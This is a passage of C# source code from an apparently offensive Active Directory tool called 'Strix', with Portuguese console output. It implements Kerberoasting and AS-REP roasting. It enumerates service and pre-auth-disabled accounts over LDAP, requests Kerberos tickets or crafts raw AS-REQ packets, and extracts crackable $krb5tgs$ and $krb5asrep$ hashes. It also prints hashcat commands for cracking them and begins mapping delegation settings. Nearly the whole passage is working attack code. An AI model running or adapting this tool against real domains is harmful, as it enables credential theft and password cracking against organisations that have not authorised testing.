                    List<Dictionary<string, object>> accounts = new List<Dictionary<string, object>>();

                    try
                    {

                        string protocolAndHost = "LDAP://";
                        
                        if (!string.IsNullOrEmpty(dc))
                        {
                            protocolAndHost += dc;
                            if (ldaps)
                                protocolAndHost += ":636";
                            protocolAndHost += "/";
                        }
                        else if (ldaps)
                        {
                            Console.WriteLine("[X] LDAPS requer um controlador de dominio (/dc).");
                            return;
                        }

                        string dn;
                        
                        if (!string.IsNullOrEmpty(ou))
                        {
                            dn = ou;
                        }
                        else
                        {
                            string[] domainParts = domain.Split('.');
                            List<string> dcParts = new List<string>();
                            foreach (string p in domainParts) dcParts.Add("DC=" + p);
                            dn = string.Join(",", dcParts.ToArray());
                        }

                        string path = protocolAndHost + dn;

                        DirectoryEntry entry = (cred == null)
                            ? new DirectoryEntry(path)
                            : new DirectoryEntry(path, cred.Domain + "\\" + cred.UserName, cred.Password);

                        DirectorySearcher searcher = new DirectorySearcher(entry);

                        string filter = "(&(objectCategory=user)(servicePrincipalName=*)(!(objectClass=computer))(!(userAccountControl:1.2.840.113556.1.4.803:=2)))";

                        if (users != null && users.Count == 1)
                        {
                            filter = "(&" + filter + "(sAMAccountName=" + escapeLdap(users[0]) + "))";
                        }
                        else if (users != null && users.Count > 1)
                        {
                            string orClause = "";
                            foreach (string u in users) orClause += "(sAMAccountName=" + escapeLdap(u) + ")";
                            filter = "(&" + filter + "(|" + orClause + "))";
                        }

                        if (!string.IsNullOrEmpty(ldapFilter))
                            filter = "(&" + filter + ldapFilter + ")";

                        searcher.Filter = filter;
                        searcher.PropertiesToLoad.Add("samaccountname");
                        searcher.PropertiesToLoad.Add("serviceprincipalname");
                        searcher.PropertiesToLoad.Add("msds-supportedencryptiontypes");
                        searcher.PropertiesToLoad.Add("useraccountcontrol");
                        searcher.PropertiesToLoad.Add("pwdlastset");

                        if (resultLimit > 0) searcher.SizeLimit = resultLimit;

                        SearchResultCollection results = searcher.FindAll();

                        foreach (SearchResult result in results)
                        {
                            Dictionary<string, object> acc = new Dictionary<string, object>();

                            acc["sam"] = getProp(result, "samaccountname");

                            List<string> spns = new List<string>();
                            if (result.Properties.Contains("serviceprincipalname"))
                                foreach (object v in result.Properties["serviceprincipalname"])
                                    spns.Add(v.ToString());
                            acc["spns"] = spns;

                            int encTypes = getPropInt(result, "msds-supportedencryptiontypes");
                            acc["aes"] = (encTypes & AES_FLAGS) != 0;

                            int uac = getPropInt(result, "useraccountcontrol");
                            acc["preauth"] = (uac & UAC_DONT_REQUIRE_PREAUTH) == 0;

                            long pwdLastSet = getPropLong(result, "pwdlastset");
                            acc["pwdset"] = pwdLastSet > 0 ? (object)DateTime.FromFileTime(pwdLastSet) : null;

                            accounts.Add(acc);
                        }

                        results.Dispose();
                        searcher.Dispose();
                        entry.Dispose();
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine("[X] Erro ao consultar LDAP: " + ex.Message);
                        return;
                    }

                    if (accounts.Count == 0)
                    {
                        Console.WriteLine("[!] Nenhuma conta kerberoastable encontrada com os criterios informados.");
                        return;
                    }

                    Console.WriteLine("[*] " + accounts.Count + " conta(s) kerberoastable encontrada(s):\r\n");

                    foreach (Dictionary<string, object> acc in accounts)
                    {
                        List<string> spns = (List<string>)acc["spns"];
                        Console.WriteLine("    - " + acc["sam"]);
                        Console.WriteLine("        SPN(s)           : " + string.Join(", ", spns.ToArray()));
                        Console.WriteLine("        Suporta AES      : " + ((bool)acc["aes"] ? "Sim" : "NAO (RC4 - fraco)"));
                        Console.WriteLine("        Requer pre-auth  : " + ((bool)acc["preauth"] ? "Sim" : "NAO (AS-REP roastable tambem!)"));
                        if (acc["pwdset"] != null)
                            Console.WriteLine("        Senha definida em: " + ((DateTime)acc["pwdset"]).ToString("yyyy-MM-dd"));
                        Console.WriteLine();
                    }

                    if (listOnly)
                    {
                        Console.WriteLine("[*] /stats informado - nenhum TGS foi solicitado.");
                        return;
                    }

                    List<string> outputLines = new List<string>();

                    foreach (Dictionary<string, object> acc in accounts)
                    {
                        List<string> spns = (List<string>)acc["spns"];
                        if (spns.Count == 0) continue;

                        string sam = (string)acc["sam"];
                        string spn = spns[0];
                        string realm = domain.ToUpper();

                        Console.WriteLine("[*] Solicitando TGS para '" + sam + "' usando SPN '" + spn + "'...");

                        byte[] apReq;
                        try
                        {
                            KerberosRequestorSecurityToken kerbToken = new KerberosRequestorSecurityToken(spn);
                            apReq = kerbToken.GetRequest();
                        }
                        catch (Exception ex)
                        {
                            Console.WriteLine("    [X] Falha: " + ex.Message + "\r\n");
                            continue;
                        }

                        if (apReq == null || apReq.Length == 0)
                        {
                            Console.WriteLine("    [X] Falha: GetRequest() retornou vazio (sem permissao ou SPN invalido).\r\n");
                            continue;
                        }

                        int krbApReqOffset = -1;
                        for (int i = 0; i < apReq.Length - 1; i++)
                        {
                            if (apReq[i] != 0x6E) continue;
                            try
                            {
                                int[] probeRef = new int[] { i };
                                if (asn1ChildCount(apReq, probeRef) > 0) { krbApReqOffset = i; break; }
                            }
                            catch { }
                        }

                        if (krbApReqOffset == -1)
                        {
                            Console.WriteLine("    [X] Falha ao localizar AP-REQ no blob retornado.\r\n");
                            continue;
                        }

                        int[] offsetRef = new int[] { krbApReqOffset };
                        Dictionary<string, object> apReqTlv = asn1Read(apReq, offsetRef);
                        Dictionary<string, object> apReqSeq = ((List<Dictionary<string, object>>)apReqTlv["children"])[0];
                        Dictionary<string, object> ticketCtx = asn1GetContext(apReqSeq, 3);
                        Dictionary<string, object> ticketApp = ((List<Dictionary<string, object>>)ticketCtx["children"])[0];
                        Dictionary<string, object> ticketSeq = ((List<Dictionary<string, object>>)ticketApp["children"])[0];
                        Dictionary<string, object> encPartCtx = asn1GetContext(ticketSeq, 3);
                        Dictionary<string, object> encryptedDataSeq = ((List<Dictionary<string, object>>)encPartCtx["children"])[0];
                        Dictionary<string, object> etypeCtx = asn1GetContext(encryptedDataSeq, 0);
                        Dictionary<string, object> cipherCtx = asn1GetContext(encryptedDataSeq, 2);

                        if (!(bool)etypeCtx["found"] || !(bool)cipherCtx["found"])
                        {
                            Console.WriteLine("    [X] Falha ao parsear AP-REQ/Ticket (estrutura ASN.1 inesperada).\r\n");
                            continue;
                        }

                        Dictionary<string, object> etypeNode = ((List<Dictionary<string, object>>)etypeCtx["children"])[0];
                        Dictionary<string, object> cipherNode = ((List<Dictionary<string, object>>)cipherCtx["children"])[0];

                        int etype = 0;
                        foreach (byte b in (byte[])etypeNode["content"]) etype = (etype << 8) | b;
                        byte[] cipherText = (byte[])cipherNode["content"];

                        string etypeName =
                            etype == 23 ? "RC4-HMAC (fraco - recomendado migrar para AES)" :
                            etype == 17 ? "AES128-CTS-HMAC-SHA1-96" :
                            etype == 18 ? "AES256-CTS-HMAC-SHA1-96" :
                            "etype desconhecido (" + etype + ")";

                        Console.WriteLine("    [+] EType: " + etypeName);

                        string hash = null;

                        if (etype == 23 && cipherText.Length >= 16)
                        {
                            byte[] checksum = new byte[16];
                            Array.Copy(cipherText, 0, checksum, 0, 16);
                            byte[] edata2 = new byte[cipherText.Length - 16];
                            Array.Copy(cipherText, 16, edata2, 0, edata2.Length);

                            hash = "$krb5tgs$23$*" + sam + "$" + realm + "$" + spn + "*$" +
                                   BitConverter.ToString(checksum).Replace("-", "").ToLower() + "$" +
                                   BitConverter.ToString(edata2).Replace("-", "").ToLower();
                        }
                        else if ((etype == 17 || etype == 18) && cipherText.Length >= 12)
                        {
                            int edata2Len = cipherText.Length - 12;
                            byte[] checksum = new byte[12];
                            byte[] edata2 = new byte[edata2Len];
                            Array.Copy(cipherText, edata2Len, checksum, 0, 12);
                            Array.Copy(cipherText, 0, edata2, 0, edata2Len);
                            hash = "$krb5tgs$" + etype + "$*" + sam + "$" + realm + "$" + spn + "*$" +
                                   BitConverter.ToString(checksum).Replace("-", "").ToLower() + "$" +
                                   BitConverter.ToString(edata2).Replace("-", "").ToLower();
                        }
                        else
                        {
                            Console.WriteLine("    [X] Nao foi possivel formatar o hash (etype nao suportado ou ciphertext curto).\r\n");
                            continue;
                        }

                        string line = simpleOutput ? (sam + ":" + hash) : hash;
                        outputLines.Add(line);

                        if (string.IsNullOrEmpty(outFile))
                        {
                            Console.WriteLine();
                            Console.WriteLine(line);
                            Console.WriteLine();
                        }

                        if (delay > 0) Thread.Sleep(delay);
                    }

                    if (!string.IsNullOrEmpty(outFile))
                    {
                        File.WriteAllLines(outFile, outputLines.ToArray());
                        Console.WriteLine("\r\n[*] " + outputLines.Count + " hash(es) gravado(s) em: " + outFile);
                        Console.WriteLine("[*] Use: hashcat -m 13100 (RC4) / -m 19600 (AES128) / -m 19700 (AES256)");
                    }
                }

        private static void ShowRoastHelp()
        {
            Console.WriteLine("    Strix.exe roast");
            Console.WriteLine();
            Console.WriteLine("  Parameters:");
            Console.WriteLine("    /help                 Menu de ajuda");
            Console.WriteLine("    /all                  Enumerar todas as contas com SPN");
            Console.WriteLine("    /user:<username>      Especificar apenas um arquivo");
            Console.WriteLine("    /users:<list/file>    Especificar múltiplos usuários ou um arquivo");
            Console.WriteLine("    /domain:<domain>      Especificar o domínio");
            Console.WriteLine("    /dc:<hostname>        Especificar um Domain Controler");
            Console.WriteLine("    /ou:<DN>              Especificar um DN base de pesquisa");
            Console.WriteLine("    /stats                Apenas enumerar alvos");
            Console.WriteLine("    /simple               Exibir apenas o hash");
            Console.WriteLine("    /outfile:<path>       Salvar hashes em um arquivo");
            Console.WriteLine("    /delay:<ms>           Delay entre as requisições para cada conta");
            Console.WriteLine("    /ldaps                Utilizar LDAPS");
            Console.WriteLine();
        }

        public static void FindASREPRoastable()
        {
            PrintColored("[*] Buscando contas com AS-REP Roasting (Pre-autenticacao Kerberos desativada)...", ConsoleColor.Yellow);
            try
            {
                using (DirectorySearcher searcher = new DirectorySearcher())
                {
                    searcher.Filter = "(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))";
                    searcher.PropertiesToLoad.Add("sAMAccountName");

                    int count = 0;
                    foreach (SearchResult result in searcher.FindAll())
                    {
                        string sam = result.Properties["sAMAccountName"][0].ToString();
                        Console.WriteLine(String.Format("    [!] AS-REP Roastable User: {0}", sam));
                        count++;
                    }
                    PrintColored(String.Format("[*] Total de contas AS-REP Roastable encontradas: {0}", count), ConsoleColor.DarkGray);
                }
            }
            catch (Exception ex)
            {
                PrintColored(String.Format("[-] Erro ao buscar alvos AS-REP: {0}", ex.Message), ConsoleColor.Red);
            }
        }
        
        private static string GetPrincipalType(string sid)
        {
            try
            {
                using (DirectoryEntry entry = new DirectoryEntry("LDAP://<SID=" + sid + ">"))
                {
                    string objectClass = entry.SchemaClassName;

                    if (String.Equals(objectClass, "user", StringComparison.OrdinalIgnoreCase))
                        return "User";

                    if (String.Equals(objectClass, "computer", StringComparison.OrdinalIgnoreCase))
                        return "Computer";

                    if (String.Equals(objectClass, "group", StringComparison.OrdinalIgnoreCase))
                        return "Group";
                }
            }
            catch { }

            return "Unknown";
        }

        public static void ASRep(string[] args)
        {
            Dictionary<string, string> a = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            int start = args != null && args.Length > 0 &&
                args[0].Equals("rep", StringComparison.OrdinalIgnoreCase) ? 1 : 0;

            if (args != null)
            {
                for (int i = start; i < args.Length; i++)
                {
                    string arg = args[i];
                    if (string.IsNullOrEmpty(arg) || !arg.StartsWith("/")) continue;

                    int p = arg.IndexOf(':');
                    a[arg.Substring(0, p < 0 ? arg.Length : p).ToLowerInvariant()] =
                        p < 0 ? "True" : arg.Substring(p + 1).Trim('"');
                }
            }

            if (a.Count == 0 || a.ContainsKey("/help"))
            {
                Console.WriteLine("    Strix.exe asrep");
                Console.WriteLine();
                Console.WriteLine("  Parameters:");
                Console.WriteLine("    /help                 Menu de ajuda");
                Console.WriteLine("    /all                  Consultar contas habilitadas via LDAP");
                Console.WriteLine("    /user:<username>      Consultar um usuario diretamente");
                Console.WriteLine("    /users:<list/file>    Consultar multiplos usuarios ou arquivo");
                Console.WriteLine("    /domain:<domain>      Especificar o dominio");
                Console.WriteLine("    /dc:<hostname>        Especificar o Domain Controller");
                Console.WriteLine("    /ou:<DN>              Especificar um DN base de pesquisa");
                Console.WriteLine("    /ldapfilter:<filter>  Filtro LDAP adicional");
                Console.WriteLine("    /creduser:DOM\\user   Credencial LDAP");
                Console.WriteLine("    /credpassword:<pass>  Senha da credencial LDAP");
                Console.WriteLine("    /ldaps                Utilizar LDAPS");
                Console.WriteLine("    /stats                Apenas enumerar alvos");
                Console.WriteLine("    /simple               Exibir apenas o hash");
                Console.WriteLine("    /outfile:<path>       Salvar hashes em arquivo");
                Console.WriteLine("    /resultlimit:<n>      Limitar resultados LDAP");
                Console.WriteLine("    /delay:<ms>           Intervalo entre solicitacoes");
                return;
            }

            bool all = a.ContainsKey("/all");
            bool simple = a.ContainsKey("/simple");
            bool stats = a.ContainsKey("/stats");
            bool ldaps = a.ContainsKey("/ldaps");

            int selections = (all ? 1 : 0) + (a.ContainsKey("/user") ? 1 : 0) +
                (a.ContainsKey("/users") ? 1 : 0);

            if (selections != 1)
            {
                Console.WriteLine("[X] Especifique apenas um alvo: /all, /user ou /users.");
                return;
            }

            string user = a.ContainsKey("/user") ? a["/user"] : "";
            string domain = a.ContainsKey("/domain") ? a["/domain"] : "";
            string dc = a.ContainsKey("/dc") ? a["/dc"] : "";
            string ou = a.ContainsKey("/ou") ? a["/ou"] : "";
            string filter = a.ContainsKey("/ldapfilter") ? a["/ldapfilter"] : "";
            string outfile = a.ContainsKey("/outfile") ? a["/outfile"] : "";

            int delay = 0, limit = 0;

            if (a.ContainsKey("/delay") &&
                (!Int32.TryParse(a["/delay"], out delay) || delay < 0 || delay == 0 && a["/delay"] == "True"))
            {
                Console.WriteLine("[X] Valor invalido para /delay.");
                return;
            }

            if (delay > 0 && delay < 100)
            {
                Console.WriteLine("[X] Utilize /delay com valor igual ou superior a 100 ms.");
                return;
            }

            if (a.ContainsKey("/resultlimit") &&
                (!Int32.TryParse(a["/resultlimit"], out limit) || limit < 0))
            {
                Console.WriteLine("[X] Valor invalido para /resultlimit.");
                return;
            }

            System.Net.NetworkCredential credential = null;

            if (a.ContainsKey("/creduser"))
            {
                if (!a.ContainsKey("/credpassword"))
                {
                    Console.WriteLine("[X] /credpassword e obrigatorio com /creduser.");
                    return;
                }

                string[] parts = a["/creduser"].Split('\\');

                if (parts.Length != 2 || parts[0].Length == 0 || parts[1].Length == 0)
                {
                    Console.WriteLine("[X] Use /creduser no formato dominio\\usuario.");
                    return;
                }

                credential = new System.Net.NetworkCredential(
                    parts[1], a["/credpassword"], parts[0]);
            }

            List<string> targets = new List<string>();

            if (a.ContainsKey("/user"))
            {
                if (String.IsNullOrWhiteSpace(user))
                {
                    Console.WriteLine("[X] Informe um usuario valido.");
                    return;
                }

                targets.Add(user);
            }
            else if (a.ContainsKey("/users"))
            {
                string raw = a["/users"];

                if (File.Exists(raw))
                {
                    foreach (string line in File.ReadAllLines(raw))
                        if (!String.IsNullOrWhiteSpace(line))
                            targets.Add(line.Trim());
                }
                else
                {
                    foreach (string item in raw.Split(','))
                        if (!String.IsNullOrWhiteSpace(item))
                            targets.Add(item.Trim());
                }

                if (targets.Count == 0)
                {
                    Console.WriteLine("[X] Nenhum usuario informado.");
                    return;
                }
            }

            if (String.IsNullOrEmpty(domain))
            {
                try
                {
                    domain = System.DirectoryServices.ActiveDirectory.Domain.GetCurrentDomain().Name;
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[X] Nao foi possivel detectar o dominio: " + ex.Message);
                    Console.WriteLine("[X] Especifique /domain:<dominio>.");
                    return;
                }
            }

            if (String.IsNullOrEmpty(dc))
            {
                try
                {
                    System.DirectoryServices.ActiveDirectory.Domain current =
                        System.DirectoryServices.ActiveDirectory.Domain.GetCurrentDomain();

                    if (!current.Name.Equals(domain, StringComparison.OrdinalIgnoreCase))
                    {
                        Console.WriteLine("[X] Informe /dc para utilizar outro dominio.");
                        return;
                    }

                    dc = current.PdcRoleOwner.Name;
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[X] Nao foi possivel localizar o DC: " + ex.Message);
                    Console.WriteLine("[X] Especifique /dc:<hostname>.");
                    return;
                }
            }

            string realm = domain.ToUpperInvariant();

            Console.WriteLine("[*] Dominio alvo         : " + domain);
            Console.WriteLine("[*] DC                   : " + dc);

            if (all)
            {
                Console.WriteLine("[*] Metodo               : LDAP + AS-REQ");
                if (ldaps) Console.WriteLine("[*] LDAP                 : LDAPS");
            }
            else
            {
                Console.WriteLine("[*] Metodo               : AS-REQ direto");
                Console.WriteLine("[*] Usuarios alvo        : " + String.Join(", ", targets.ToArray()));
            }

            Console.WriteLine();

            if (all)
            {
                try
                {
                    string dn = ou;

                    if (String.IsNullOrEmpty(dn))
                    {
                        List<string> dcParts = new List<string>();
                        foreach (string part in domain.Split('.'))
                            dcParts.Add("DC=" + part);

                        dn = String.Join(",", dcParts.ToArray());
                    }

                    string path = "LDAP://" + dc + (ldaps ? ":636" : "") + "/" + dn;

                    using (DirectoryEntry entry = credential == null
                        ? new DirectoryEntry(path)
                        : new DirectoryEntry(path,
                            credential.Domain + "\\" + credential.UserName,
                            credential.Password))
                    using (DirectorySearcher searcher = new DirectorySearcher(entry))
                    {
                        string ldap = "(&(objectCategory=person)(objectClass=user)" +
                            "(!(userAccountControl:1.2.840.113556.1.4.803:=2)))";

                        if (!String.IsNullOrEmpty(filter))
                            ldap = "(&" + ldap + filter.Trim() + ")";

                        searcher.Filter = ldap;
                        searcher.PageSize = 1000;
                        searcher.PropertiesToLoad.Add("samaccountname");

                        if (limit > 0) searcher.SizeLimit = limit;

                        using (SearchResultCollection results = searcher.FindAll())
                        {
                            foreach (SearchResult result in results)
                            {
                                if (result.Properties.Contains("samaccountname") &&
                                    result.Properties["samaccountname"].Count > 0)
                                {
                                    string sam = result.Properties["samaccountname"][0].ToString();
                                    if (!String.IsNullOrEmpty(sam)) targets.Add(sam);
                                }
                            }
                        }
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[X] Erro ao consultar LDAP: " + ex.Message);
                    return;
                }
            }

            List<string> uniqueTargets = new List<string>();
            HashSet<string> seenTargets = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (string target in targets)
            {
                if (seenTargets.Add(target))
                    uniqueTargets.Add(target);
            }

            targets = uniqueTargets;

            if (targets.Count == 0)
            {
                Console.WriteLine("[!] Nenhuma conta encontrada.");
                return;
            }

            Console.WriteLine("[*] Total de usuarios: " + targets.Count);

            if (stats)
            {
                foreach (string target in targets)
                    Console.WriteLine("    - " + target);

                Console.WriteLine("\r\n[*] /stats informado - nenhuma solicitacao AS-REQ foi enviada.");
                return;
            }

            List<string> hashes = new List<string>();

            foreach (string target in targets)
            {
                string sam = target;

                if (sam.IndexOf('\\') >= 0)
                    sam = sam.Substring(sam.LastIndexOf('\\') + 1);

                if (sam.IndexOf('@') >= 0)
                    sam = sam.Substring(0, sam.IndexOf('@'));

                Console.WriteLine("[*] Solicitando AS-REP para '" + sam + "'...");

                try
                {
                    byte[] response = AsrepSend(dc, AsrepBuildRequest(sam, realm));
                    AsrepNode root = AsrepRead(response, new int[] { 0 });

                    if (root.Tag == 0x7E)
                    {
                        AsrepNode seq = root.Children.Count > 0 ? root.Children[0] : null;
                        AsrepNode code = AsrepContext(seq, 6);

                        int error = code == null ? -1 : AsrepInteger(code.Children[0]);

                        string message =
                            error == 6 ? "KDC_ERR_C_PRINCIPAL_UNKNOWN" :
                            error == 25 ? "KDC_ERR_PREAUTH_REQUIRED" :
                            error == 24 ? "KDC_ERR_PREAUTH_FAILED" :
                            "KRB-ERROR " + error;

                        Console.WriteLine("    [-] " + message + "\r\n");
                        continue;
                    }

                    if (root.Tag != 0x6B)
                    {
                        Console.WriteLine("    [X] Resposta inesperada: 0x" +
                            root.Tag.ToString("X2") + "\r\n");
                        continue;
                    }

                    AsrepNode sequence = root.Children[0];
                    AsrepNode encContext = AsrepContext(sequence, 6);

                    if (encContext == null || encContext.Children.Count == 0)
                        throw new Exception("Campo enc-part ausente.");

                    AsrepNode encrypted = encContext.Children[0];
                    AsrepNode etypeNode = AsrepContext(encrypted, 0);
                    AsrepNode cipherNode = AsrepContext(encrypted, 2);

                    if (etypeNode == null || cipherNode == null)
                        throw new Exception("Campos etype/cipher ausentes.");

                    int etype = AsrepInteger(etypeNode.Children[0]);
                    byte[] cipher = AsrepContextValue(cipherNode);

                    if (cipher == null || cipher.Length == 0)
                        throw new Exception("Cipher vazio.");

                    string hash;

                    if (etype == 23)
                    {
                        if (cipher.Length <= 16)
                            throw new Exception("Cipher RC4 invalido.");

                        byte[] checksum = new byte[16];
                        byte[] edata = new byte[cipher.Length - 16];

                        Array.Copy(cipher, 0, checksum, 0, 16);
                        Array.Copy(cipher, 16, edata, 0, edata.Length);

                        hash = "$krb5asrep$23$" + sam + "@" + realm + ":" +
                            AsrepHex(checksum) + "$" + AsrepHex(edata);
                    }
                    else if (etype == 17 || etype == 18)
                    {
                        if (cipher.Length <= 12)
                            throw new Exception("Cipher AES invalido.");

                        int length = cipher.Length - 12;
                        byte[] edata = new byte[length];
                        byte[] checksum = new byte[12];

                        Array.Copy(cipher, 0, edata, 0, length);
                        Array.Copy(cipher, length, checksum, 0, 12);

                        hash = "$krb5asrep$" + etype + "$" + sam + "$" +
                            realm + "$" + AsrepHex(checksum) + "$" + AsrepHex(edata);
                    }
                    else
                    {
                        Console.WriteLine("    [!] EType nao suportado: " + etype + "\r\n");
                        continue;
                    }

                    Console.WriteLine("    [+] AS-REP recebido.");
                    Console.WriteLine("    [+] EType: " + etype);

                    hashes.Add(simple ? sam + ":" + hash : hash);

                    if (String.IsNullOrEmpty(outfile))
                        Console.WriteLine("\r\n" + (simple ? sam + ":" + hash : hash) + "\r\n");
                }
                catch (Exception ex)
                {
                    Console.WriteLine("    [X] Erro: " + ex.Message + "\r\n");
                }

                if (delay > 0) Thread.Sleep(delay);
            }

            if (!String.IsNullOrEmpty(outfile))
            {
                try
                {
                    File.WriteAllLines(outfile, hashes.ToArray());
                    Console.WriteLine("\r\n[*] " + hashes.Count + " hash(es) gravado(s) em: " + outfile);
                }
                catch (Exception ex)
                {
                    Console.WriteLine("[X] Erro ao salvar arquivo: " + ex.Message);
                }
            }

            Console.WriteLine("[*] AS-REP recebido(s): " + hashes.Count);

            if (hashes.Count > 0)
            {
                Console.WriteLine("[*] Hashcat:");
                Console.WriteLine("    RC4    : hashcat -m 18200 hashes.txt wordlist.txt");
                Console.WriteLine("    AES128 : hashcat -m 32100 hashes.txt wordlist.txt");
                Console.WriteLine("    AES256 : hashcat -m 32200 hashes.txt wordlist.txt");
            }
        }

        /* AS-REP helpers */

        private class AsrepNode
        {
            public byte Tag;
            public byte[] Content;
            public List<AsrepNode> Children = new List<AsrepNode>();
        }

        private static byte[] AsrepDer(int tag, byte[] data)
        {
            List<byte> result = new List<byte>();
            result.Add((byte)tag);

            int length = data.Length;

            if (length < 128)
                result.Add((byte)length);
            else
            {
                List<byte> bytes = new List<byte>();
                while (length > 0)
                {
                    bytes.Insert(0, (byte)(length & 0xFF));
                    length >>= 8;
                }

                result.Add((byte)(0x80 | bytes.Count));
                result.AddRange(bytes);
            }

            result.AddRange(data);
            return result.ToArray();
        }

        private static byte[] AsrepJoin(params byte[][] items)
        {
            List<byte> result = new List<byte>();
            foreach (byte[] item in items) result.AddRange(item);
            return result.ToArray();
        }

        private static byte[] AsrepSeq(byte[] data)
        {
            return AsrepDer(0x30, data);
        }

        private static byte[] AsrepCtx(int number, byte[] data)
        {
            return AsrepDer(0xA0 + number, data);
        }

        private static byte[] AsrepInt(int value)
        {
            List<byte> bytes = new List<byte>();

            do
            {
                bytes.Insert(0, (byte)(value & 0xFF));
                value >>= 8;
            }
            while (value > 0);

            if ((bytes[0] & 0x80) != 0) bytes.Insert(0, 0);

            return AsrepDer(0x02, bytes.ToArray());
        }

        private static byte[] AsrepString(string value)
        {
            return AsrepDer(0x1B, System.Text.Encoding.ASCII.GetBytes(value));
        }

        private static byte[] AsrepTime(DateTime value)
        {
            return AsrepDer(0x18,
                System.Text.Encoding.ASCII.GetBytes(
                    value.ToUniversalTime().ToString("yyyyMMddHHmmssZ")));
        }

        private static byte[] AsrepBuildRequest(string user, string realm)
        {
            byte[] cname = AsrepSeq(AsrepJoin(
                AsrepCtx(0, AsrepInt(1)),
                AsrepCtx(1, AsrepSeq(AsrepString(user)))));

            byte[] sname = AsrepSeq(AsrepJoin(
                AsrepCtx(0, AsrepInt(2)),
                AsrepCtx(1, AsrepSeq(
                    AsrepJoin(AsrepString("krbtgt"), AsrepString(realm))))));

            byte[] options = AsrepDer(0x03, new byte[] { 0, 0, 0, 0, 0 });

            byte[] random = new byte[4];

            using (System.Security.Cryptography.RandomNumberGenerator rng =
                System.Security.Cryptography.RandomNumberGenerator.Create())
                rng.GetBytes(random);

            int nonce = BitConverter.ToInt32(random, 0) & 0x7FFFFFFF;

            byte[] body = AsrepSeq(AsrepJoin(
                AsrepCtx(0, options),
                AsrepCtx(1, cname),
                AsrepCtx(2, AsrepString(realm)),
                AsrepCtx(3, sname),
                AsrepCtx(5, AsrepTime(DateTime.UtcNow.AddHours(10))),
                AsrepCtx(7, AsrepInt(nonce)),
                AsrepCtx(8, AsrepSeq(AsrepJoin(
                    AsrepInt(23), AsrepInt(18), AsrepInt(17))))));

            byte[] request = AsrepSeq(AsrepJoin(
                AsrepCtx(1, AsrepInt(5)),
                AsrepCtx(2, AsrepInt(10)),
                AsrepCtx(4, body)));

            return AsrepDer(0x6A, request);
        }

        private static byte[] AsrepSend(string hostname, byte[] request)
        {
            using (System.Net.Sockets.TcpClient client = new System.Net.Sockets.TcpClient())
            {
                client.SendTimeout = 10000;
                client.ReceiveTimeout = 10000;
                client.Connect(hostname, 88);

                using (System.Net.Sockets.NetworkStream stream = client.GetStream())
                {
                    int length = request.Length;
                    byte[] header = new byte[] {
                        (byte)(length >> 24), (byte)(length >> 16),
                        (byte)(length >> 8), (byte)length
                    };

                    stream.Write(header, 0, 4);
                    stream.Write(request, 0, request.Length);

                    AsrepReadExact(stream, header, 4);

                    long responseLength =
                        ((long)header[0] << 24) |
                        ((long)header[1] << 16) |
                        ((long)header[2] << 8) |
                        header[3];

                    if (responseLength <= 0 || responseLength > 1048576)
                        throw new Exception("Tamanho de resposta Kerberos invalido.");

                    byte[] response = new byte[(int)responseLength];
                    AsrepReadExact(stream, response, response.Length);
                    return response;
                }
            }
        }

        private static void AsrepReadExact(
            System.Net.Sockets.NetworkStream stream, byte[] buffer, int length)
        {
            int received = 0;

            while (received < length)
            {
                int count = stream.Read(buffer, received, length - received);
                if (count <= 0) throw new Exception("Resposta Kerberos incompleta.");
                received += count;
            }
        }

        private static AsrepNode AsrepRead(byte[] data, int[] offset)
        {
            if (offset[0] + 2 > data.Length)
                throw new Exception("ASN.1: estrutura incompleta.");

            AsrepNode node = new AsrepNode();
            node.Tag = data[offset[0]++];

            int length = data[offset[0]++];

            if ((length & 0x80) != 0)
            {
                int count = length & 0x7F;

                if (count == 0 || count > 4 || offset[0] + count > data.Length)
                    throw new Exception("ASN.1: tamanho invalido.");

                length = 0;

                for (int i = 0; i < count; i++)
                    length = (length << 8) | data[offset[0]++];
            }

            if (length < 0 || offset[0] + length > data.Length)
                throw new Exception("ASN.1: conteudo truncado.");

            node.Content = new byte[length];
            Array.Copy(data, offset[0], node.Content, 0, length);

            int end = offset[0] + length;

            if ((node.Tag & 0x20) != 0)
            {
                while (offset[0] < end)
                    node.Children.Add(AsrepRead(data, offset));

                if (offset[0] != end)
                    throw new Exception("ASN.1: estrutura filha invalida.");
            }
            else
            {
                offset[0] = end;
            }

            return node;
        }

        private static AsrepNode AsrepContext(AsrepNode node, int number)
        {
            if (node == null) return null;

            foreach (AsrepNode child in node.Children)
                if (child.Tag == 0xA0 + number)
                    return child;

            return null;
        }

        private static byte[] AsrepContextValue(AsrepNode node)
        {
            if (node == null || node.Children.Count == 0) return null;
            return node.Children[0].Content;
        }

        private static int AsrepInteger(AsrepNode node)
        {
            if (node == null || node.Content.Length == 0 || node.Content.Length > 4)
                throw new Exception("ASN.1: INTEGER invalido.");

            int value = 0;
            foreach (byte b in node.Content)
                value = (value << 8) | b;

            return value;
        }

        private static string AsrepHex(byte[] data)
        {
            return BitConverter.ToString(data).Replace("-", "").ToLowerInvariant();
        }

        public static void FindDelegations()
        {
            PrintColored("[*] Mapeando configuracoes de Delegacao...", ConsoleColor.Yellow);
            try
            {
                // 1. Unconstrained Delegation
                PrintColored("\n[*] [1/3] Verificando Unconstrained Delegation...", ConsoleColor.Cyan);
                using (DirectorySearcher searcherUnc = new DirectorySearcher())
                {
                    searcherUnc.Filter = "(&(|(objectCategory=computer)(objectCategory=person))(userAccountControl:1.2.840.113556.1.4.803:=524288))";
                    searcherUnc.PropertiesToLoad.Add("sAMAccountName");
                    searcherUnc.PropertiesToLoad.Add("operatingSystem");

                    int uncCount = 0;
                    foreach (SearchResult res in searcherUnc.FindAll())
                    {
                        string name = res.Properties["sAMAccountName"].Count > 0 ? res.Properties["sAMAccountName"][0].ToString() : "N/A";
                        string os = res.Properties["operatingSystem"].Count > 0 ? res.Properties["operatingSystem"][0].ToString() : "N/A";

                        Console.WriteLine(String.Format("    [!] Unconstrained Host/User: {0,-20} | OS: {1}", name, os));
                        uncCount++;
                    }
                    if (uncCount == 0) PrintColored("    [+] Nenhuma delegacao irrestrita encontrada.", ConsoleColor.DarkGray);
                }

                // 2. Constrained Delegation
                PrintColored("\n[*] [2/3] Verificando Constrained Delegation e Protocol Transition...", ConsoleColor.Cyan);
